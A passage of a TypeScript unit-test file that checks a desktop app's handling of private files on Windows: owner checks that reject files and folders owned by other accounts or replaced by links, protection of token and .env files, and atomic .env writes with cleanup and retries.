        expect(await verdict).toEqual(new PrivateFolderError('cannot-remove-shared-folder', path.join(real, 'uv')));
      } finally {
        rm.mockRestore();
      }
    });

    /* The checkouts folders are listed last, each on its own, and only while
     * it is the user's own folder: nothing below another account's folder,
     * or below a link, is the user's to judge. */
    it('lists nothing below a coding folder another account owns, and names that folder alone', async () => {
      const coding = folder(path.join(real, 'coding'), 0o700);
      write(path.join(coding, 'task-1', 'README.md'), 0o600);
      windowsTools({ owners: { [coding]: ANOTHER_ACCOUNT } });

      const refused = await refusalOf(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile }));

      expect(refused).toMatchObject({ refusal: 'another-owner-in-home', named: { entries: [coding], count: 1 } });
      expect(ownerReads.flat().filter((entry) => entry.startsWith(`${coding}${path.sep}`))).toEqual([]);
    });

    it('lists nothing below a coding folder that became a link after the walk listed it', async () => {
      const coding = folder(path.join(real, 'coding'), 0o700);
      const elsewhere = folder(path.join(root, 'elsewhere'), 0o700);
      write(path.join(elsewhere, 'README.md'), 0o600);
      windowsTools({
        duringOwnerRead: (paths) => {
          if (!paths.includes(coding) || fs.lstatSync(coding).isSymbolicLink()) return;
          fs.rmdirSync(coding);
          fs.symlinkSync(elsewhere, coding);
        },
      });

      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

      expect(fs.lstatSync(coding).isSymbolicLink()).toBe(true);
      expect(ownerReads.flat().filter((entry) => entry.startsWith(`${coding}${path.sep}`))).toEqual([]);
    });

    it('checks the store roots without reading owners below coding/ under a home, account or organization', async () => {
      const theirs = write(path.join(real, 'files', 'upload.txt'), 0o666, 'planted');
      const checkout = write(path.join(real, 'coding', 'task-1', 'repo', 'README.md'), 0o600);
      const inAccountRoot = write(path.join(real, 'accounts', 'a', 'coding', 'task-2', 'README.md'), 0o600);
      const inOrg = write(path.join(real, 'accounts', 'a', 'orgs', 'org', 'CODING', 'task', 'README.md'), 0o600);
      const inTask = write(path.join(real, 'accounts', 'a', 'orgs', 'org', 'projects', 'project', '.claude-mindshub', 'tasks', 'task', 'README.md'), 0o600);
      windowsTools({ owners: { [theirs]: ANOTHER_ACCOUNT, [inAccountRoot]: ANOTHER_ACCOUNT, [inOrg]: ANOTHER_ACCOUNT, [inTask]: ANOTHER_ACCOUNT } });
      const answer = execFile.getMockImplementation()!;
      const refusedBeforeCheckouts: boolean[] = [];
      execFile.mockImplementation((cmd: string, args: string[], opts: { env?: Record<string, string> }, cb: (err: Error | null, stdout?: string) => void) => {
        const paths = cmd === POWERSHELL ? ownerReadPaths(opts.env) : undefined;
        if (paths?.includes(checkout) || paths?.includes(inAccountRoot)) refusedBeforeCheckouts.push(startRefusalOfHome(linked)?.entry === theirs);
        return answer(cmd, args, opts, cb);
      });

      const refused = await refusalOf(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile }));

      expect(refusedBeforeCheckouts).toEqual([]);
      for (const file of [inOrg, inTask]) expect(ownerReads.flat()).not.toContain(file);
      // The owner read of the store roots reads each checkouts folder itself, and nothing below it.
      const storeRoots = ownerReads.find((paths) => paths.includes(theirs))!;
      expect(storeRoots).toEqual(expect.arrayContaining([path.join(real, 'coding'), path.join(real, 'accounts', 'a', 'coding')]));
      expect(storeRoots.filter((entry) => entry.includes(`${path.sep}coding${path.sep}`))).toEqual([]);
      expect(refused).toMatchObject({ refusal: 'another-owner-in-home', named: { entries: [theirs], count: 1 } });
      expect(fs.readFileSync(theirs, 'utf8')).toBe('planted');
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
    });
  });

  /* The token load runs before the boot step, and the boot goes on past its
   * wait for the list, so a file in a home outside the profile is read
   * before its walk has run, while the home may still be as open as an older
   * build left it. */
  describe('readOwnFileSync, in a home outside the profile the walk has not checked', () => {
    const SKIPPED = 'private_files_skipped_a_file_another_account_owns_in_a_home';
    const UNREAD = 'private_files_could_not_read_the_owner_of_a_file_in_a_home';
    const USED_AS_IT_IS = 'private_files_uses_homes_outside_the_profile_as_they_are_where_windows_wont_run_the_owner_read';
    let profile: string;
    let real: string;
    beforeEach(() => {
      profile = folder(path.join(root, 'profile'), 0o700);
      real = folder(path.join(root, 'other-drive', 'cowork'), 0o755);
    });
    const read = (file: string) => readOwnTextFileSync(file, { ...WINDOWS, profile });

    it('reads a file only once its own owner read accepts it, held with share mode 0, one owner read per file, and again for a file renamed over the name', async () => {
      const mine = write(path.join(real, 'state.json'), 0o644, '{}');
      const theirs = write(path.join(real, 'refresh-token.dat'), 0o666, 'planted');
      windowsTools({ owners: { [theirs]: ANOTHER_ACCOUNT } });
      const temp = folder(path.join(profile, 'Temp'), 0o700);

      await asWindowsProcess({ profile, temp }, async () => {
        expect(read(theirs)).toBeNull();
        expect([read(mine), read(mine)]).toEqual(['{}', '{}']);
      });
      expect(ownerReads).toEqual([[theirs], [mine]]);
      expect(warnings(SKIPPED)).toHaveLength(1);
      expect(control.exclusiveOpens.map(({ entry }) => entry)).toEqual([theirs, mine, mine]);

      writePrivateFileSync(theirs, 'mine now');
      windowsTools();
      expect(read(theirs)).toBe('mine now');
    });

    it.each([
      ['Windows won’t show the owner of', 'denied'],
      ['Windows reports as a junction or a symbolic link', 'link'],
    ] as const)('reads as none a file %s', (_case, owner) => {
      const file = write(path.join(real, '.env'), 0o644, 'PLANTED=1');
      windowsTools({ owners: { [file]: owner } });

      expect(read(file)).toBeNull();
    });

    it('reads as none a symbolic link at the name, with no owner read', () => {
      const target = write(path.join(root, 'mine.json'), 0o600, '{}');
      const link = path.join(real, 'state.json');
      fs.symlinkSync(target, link);
      windowsTools();

      expect(read(link)).toBeNull();
      expect(ownerReads).toEqual([]);
    });

    /* One owner read that fails while PowerShell itself runs, as one past its
     * time limit does. The file may be the user's own, so it is neither read
     * nor taken for no file: a reader takes it as none, and a write that
     * merges into it writes nothing. */
    it('retries transient owner failures without disabling checks for the rest of the launch', () => {
      const file = write(path.join(real, 'refresh-token.dat'), 0o600, 'mine');
      windowsTools({ ownerReadFails: true });

      expect(() => read(file)).toThrow(OwnerUnread);
      expect(() => read(file)).toThrow(OwnerUnread);
      expect(ownerReads).toHaveLength(2);
      windowsTools();
      expect(read(file)).toBe('mine');
      expect(warnings(UNREAD)).toHaveLength(2);
      expect(warnings(USED_AS_IT_IS)).toEqual([]);
    });

    /* As where AppLocker blocks PowerShell: no owner read, no list and no
     * walk can ever run there, so the home is used as Cowork uses a volume
     * with no access lists. A module of its own, since that holds for the
     * rest of the process. */
    it('uses the home as it is where Windows runs no PowerShell at all: one warning, no list and no walk, and its files read and written as they are', async () => {
      vi.resetModules();
      const files = await import('./private-files');
      const { updateEnvFile } = await import('./dotenv-update');
      const keys = 'ANTON_ANTHROPIC_API_KEY=sk-ant-1\n';
      const env = write(path.join(real, '.env'), 0o600, keys);
      const temp = folder(path.join(profile, 'Temp'), 0o700);
      windowsTools({ powershellBlocked: true });

      await files.restrictHomeOutsideProfile(real, { ...WINDOWS, profile });

      expect(applies()).toEqual([]);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
      expect(files.readOwnTextFileSync(env, { ...WINDOWS, profile })).toBe(keys);
      await asWindowsProcess({ profile, temp }, () => updateEnvFile(env, (existing) => `${existing ?? ''}COWORK_THEME=light\n`));
      expect(fs.readFileSync(env, 'utf8')).toBe(`${keys}COWORK_THEME=light\n`);
      // A later boot in the same process asks Windows nothing more.
      const runs = execFile.mock.calls.length;
      await files.restrictHomeOutsideProfile(real, { ...WINDOWS, profile });
      expect(execFile.mock.calls.length).toBe(runs);
      expect(warnings(USED_AS_IT_IS)).toHaveLength(1);
      expect(warnings(UNREAD)).toEqual([]);
    });

    it('reads a file as it is, and says so once, where the first owner read before boot finds PowerShell blocked', () => {
      vi.resetModules();
      return import('./private-files').then((files) => {
        const token = write(path.join(real, 'refresh-token.dat'), 0o600, 'mine');
        const state = write(path.join(real, 'state.json'), 0o600, '{}');
        windowsTools({ powershellBlocked: true });

        expect([files.readOwnTextFileSync(token, { ...WINDOWS, profile }), files.readOwnTextFileSync(state, { ...WINDOWS, profile })]).toEqual(['mine', '{}']);
        expect(warnings(USED_AS_IT_IS)).toHaveLength(1);
        expect(warnings(UNREAD)).toEqual([]);
      });
    });

    /* A machine too busy to answer, as during a VDI login storm or a full
     * Defender scan: the owner read runs past its time limit, and so does
     * the language-mode question that follows it. That is no Windows that
     * won't run the owner read, so the file stays unread, nothing says the
     * home is used as it is, and the next boot step still gives the home its
     * list and its walk. A module of its own, as the case it must not reach
     * holds for the rest of the process. */
    it.each([{ powershellTimesOut: true }, { powershellBusy: true }])('keeps a file unread and retries after a transient owner read and diagnostic failure (%o)', async (fault) => {
      vi.resetModules();
      const files = await import('./private-files');
      const file = write(path.join(real, 'refresh-token.dat'), 0o600, 'mine');
      windowsTools(fault);

      expect(() => files.readOwnTextFileSync(file, { ...WINDOWS, profile })).toThrow(files.OwnerUnread);

      const asked = execFileSync.mock.calls.filter(([cmd]) => cmd === POWERSHELL).map(([, , opts]) => ((opts as { env: Record<string, string> }).env.COWORK_PRIVATE_PATHS_FILE === undefined ? 'language mode' : 'owner read'));
      expect(asked).toEqual(['owner read', 'language mode']);
      expect(warnings(USED_AS_IT_IS)).toEqual([]);
      expect(warnings(UNREAD)).toHaveLength(1);

      windowsTools();
      await files.restrictHomeOutsideProfile(real, { ...WINDOWS, profile });
      expect(applies()).toHaveLength(1);
    });

    /* A settings save reads the dotenv, merges its change in, and writes the
     * result back. A dotenv it could not read must not read as empty there,
     * or the write would replace the user's other keys with that one change. */
    it('keeps every key of the user’s dotenv when an update can’t learn its owner, and writes nothing', async () => {
      const keys = 'ANTON_ANTHROPIC_API_KEY=sk-ant-1\nANTON_OPENAI_API_KEY=sk-2\n';
      const env = write(path.join(real, '.env'), 0o600, keys);
      const temp = folder(path.join(profile, 'Temp'), 0o700);
      const setTheme = (existing: string | null) => `${(existing ?? '').split('\n').filter((line) => line !== '' && !line.startsWith('COWORK_THEME=')).map((line) => `${line}\n`).join('')}COWORK_THEME=light\n`;
      windowsTools({ ownerReadFails: true });

      await asWindowsProcess({ profile, temp }, async () => {
        await expect(updateEnvFile(env, setTheme)).rejects.toBeInstanceOf(OwnerUnread);
        expect(readEnvFileAt(env)).toEqual({});
      });

      expect(fs.readFileSync(env, 'utf8')).toBe(keys);
      expect(fs.readdirSync(real)).toEqual(['.env']);

      // The same update, where Windows reports the user as the owner of an account root's dotenv.
      const accountEnv = write(path.join(real, 'accounts', 'a', '.env'), 0o600, keys);
      windowsTools();
      await asWindowsProcess({ profile, temp }, () => updateEnvFile(accountEnv, setTheme));
      expect(fs.readFileSync(accountEnv, 'utf8')).toBe(`${keys}COWORK_THEME=light\n`);
    });

    it('reads with no owner read of its own a file inside the profile, and one in a home the walk has checked', async () => {
      const inside = write(path.join(profile, '.cowork', 'state.json'), 0o600, '{}');
      const walked = write(path.join(real, 'state.json'), 0o600, '{"walked":true}');
      windowsTools();
      await restrictHomeOutsideProfile(real, { ...WINDOWS, profile });
      ownerReads = [];

      expect([read(inside), read(walked)]).toEqual(['{}', '{"walked":true}']);
      expect(ownerReads).toEqual([]);
    });
  });
});

/* The canonical private `.env` writer. At sign-in finalize on Windows it runs
 * while the old server still holds the file open, so it must write atomically
 * (never truncating the user's other credentials) and ride out a transient
 * lock on the rename instead of throwing. */
describe('writeEnvFileAtomic', () => {
  let dir: string;
  let target: string;
  beforeEach(() => {
    dir = path.join(root, 'env-home');
    fs.mkdirSync(dir);
    target = path.join(dir, '.env');
  });

  it.each(['private', 'settings'])('cleans up a partial %s write without touching the previous file', async (writer) => {
    const old = write(path.join(dir, 'preferences'), 0o600, 'previous');
    control.failPartialWrite = true;
    if (writer === 'private') expect(() => writePrivateFileSync(old, 'replacement')).toThrow('disk full');
    else await expect(writeEnvFileAtomic(old, 'replacement')).rejects.toThrow('disk full');
    expect(fs.readFileSync(old, 'utf8')).toBe('previous');
    expect(fs.readdirSync(dir)).toEqual(['preferences']);
  });

  it.each(['private', 'settings'])('does not truncate or unlink a pre-existing %s temporary name', async (writer) => {
    control.onOpenSync = (entry, phase) => {
      if (phase === 'before' && entry.startsWith(target + '.')) {
        control.onOpenSync = null;
        fs.writeFileSync(entry, 'already there');
      }
    };
    if (writer === 'private') expect(() => writePrivateFileSync(target, 'replacement')).toThrow(/EEXIST/);
    else await expect(writeEnvFileAtomic(target, 'replacement')).rejects.toMatchObject({ code: 'EEXIST' });
    const names = fs.readdirSync(dir);
    expect(names).toHaveLength(1);
    expect(fs.readFileSync(path.join(dir, names[0]), 'utf8')).toBe('already there');
  });

  it('writes content to a fresh path and leaves no temp file behind', async () => {
    await writeEnvFileAtomic(target, 'ANTON_MINDS_API_KEY=mdb_abc\n');
    expect(fs.readFileSync(target, 'utf-8')).toBe('ANTON_MINDS_API_KEY=mdb_abc\n');
    expect(fs.readdirSync(dir)).toEqual(['.env']);
  });

  it('overwrites an existing file atomically', async () => {
    fs.writeFileSync(target, 'OLD=1\n');
    await writeEnvFileAtomic(target, 'NEW=2\n');
    expect(fs.readFileSync(target, 'utf-8')).toBe('NEW=2\n');
    expect(fs.readdirSync(dir)).toEqual(['.env']);
  });

  it('creates the temp file owner-only (0o600): it holds the plaintext key through every retry', async () => {
    await writeEnvFileAtomic(target, 'X=1\n');
    expect((control.lastWriteOpts as { mode?: number } | undefined)?.mode).toBe(0o600);
  });

  it.skipIf(process.platform === 'win32')('leaves a target an older build wrote at 0644 at 0600', async () => {
    write(target, 0o644, 'OLD=1\n');
    await writeEnvFileAtomic(target, 'NEW=2\n');
    expect(modeOf(target)).toBe(0o600);
  });

  it('retries the rename through a transient EPERM and then succeeds', async () => {
    control.renameFailCode = 'EPERM';
    control.renameFailTimes = 2;
    await writeEnvFileAtomic(target, 'K=v\n', { baseDelayMs: 0 });
    expect(control.renameFailTimes).toBe(0);
    expect(fs.readFileSync(target, 'utf-8')).toBe('K=v\n');
  });

  it('gives up after exhausting attempts and cleans up the temp file', async () => {
    control.renameFailCode = 'EBUSY';
    control.renameFailTimes = Infinity;
    await expect(writeEnvFileAtomic(target, 'K=v\n', { attempts: 3, baseDelayMs: 0 })).rejects.toThrow(/EBUSY/);
    expect(fs.existsSync(target)).toBe(false);
    expect(fs.readdirSync(dir)).toEqual([]);
  });

  it('does not retry a non-lock error (e.g. ENOENT): it fails fast', async () => {
    control.renameFailCode = 'ENOENT';
    control.renameFailTimes = 5;
    await expect(writeEnvFileAtomic(target, 'K=v\n', { baseDelayMs: 0 })).rejects.toThrow(/ENOENT/);
    expect(control.renameFailTimes).toBe(4);
  });

  it('sweeps a stale orphaned .env.tmp-* but spares a fresh sibling', async () => {
    /* A hard kill between the write and the rename can leave a temp holding
     * the plaintext key; a stale one is removed, but a concurrent writer's
     * fresh temp survives. */
    const stale = path.join(dir, '.env.tmp-9999-deadbeef');
    fs.writeFileSync(stale, 'ANTON_MINDS_API_KEY=leaked\n');
    fs.utimesSync(stale, new Date(0), new Date(0));
    const fresh = path.join(dir, '.env.tmp-1234-cafebabe');
    fs.writeFileSync(fresh, 'ANTON_MINDS_API_KEY=inflight\n');

    await writeEnvFileAtomic(target, 'K=v\n');

    expect(fs.existsSync(stale)).toBe(false);
    expect(fs.existsSync(fresh)).toBe(true);
    expect(fs.readFileSync(target, 'utf-8')).toBe('K=v\n');
  });
});

describe('private voice files', () => {
  const parts = ['memory', 'voice_v2'];

  it('creates the registry and appends only to a private log', () => {
    folder(home, 0o700);
    const registry = checkedHomeFile(home, parts, 'desktops.json', true)!;
    writePrivateFileSync(registry, '{}');
    expect(readOwnTextFileSync(registry)).toBe('{}');
    appendPrivateLog(home, parts, 'call.jsonl', 'one');
    appendPrivateLog(home, parts, 'call.jsonl', 'two');
    const log = path.join(home, ...parts, 'call.jsonl');
    expect(fs.readFileSync(log, 'utf8')).toBe('onetwo');
    if (process.platform !== 'win32') expect(modeOf(log)).toBe(0o600);
  });

  it.skipIf(process.platform === 'win32').each(['voice_calls', 'voice_v2'])('refuses redirected %s logs, registry and parents', (kind) => {
    const dir = folder(path.join(home, 'memory', kind), 0o700);
    const outside = write(path.join(root, 'outside'), 0o644, 'unchanged');
    fs.symlinkSync(outside, path.join(dir, 'desktops.json'));
    fs.linkSync(outside, path.join(dir, 'log.jsonl'));
    const names = ['memory', kind];
    expect(() => checkedHomeFile(home, names, 'desktops.json', false)).toThrow();
    expect(() => checkedHomeFile(home, names, 'desktops.json', true)).toThrow();
    expect(() => appendPrivateLog(home, names, 'log.jsonl', 'changed')).toThrow();
    fs.renameSync(dir, dir + '-old');
    fs.symlinkSync(root, dir);
    expect(() => appendPrivateLog(home, names, 'outside', 'changed')).toThrow();
    expect(fs.readFileSync(outside, 'utf8')).toBe('unchanged');
    expect(modeOf(outside)).toBe(0o644);
  });
});
